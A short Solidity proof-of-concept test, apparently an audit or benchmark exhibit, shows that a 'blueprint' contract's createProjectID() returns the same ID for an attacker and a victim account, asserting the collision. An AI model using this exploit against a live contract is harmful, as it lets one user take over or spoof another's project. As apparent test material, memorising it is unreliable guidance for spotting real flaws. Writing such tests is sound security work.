// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        vm.prank(attacker);
        bytes32 attackerProjectId = blueprint.createProjectID();

        vm.prank(victim);
        bytes32 victimProjectId = blueprint.createProjectID();

        assertEq(attackerProjectId, victimProjectId, "cross-account project IDs did not collide");
    }
}
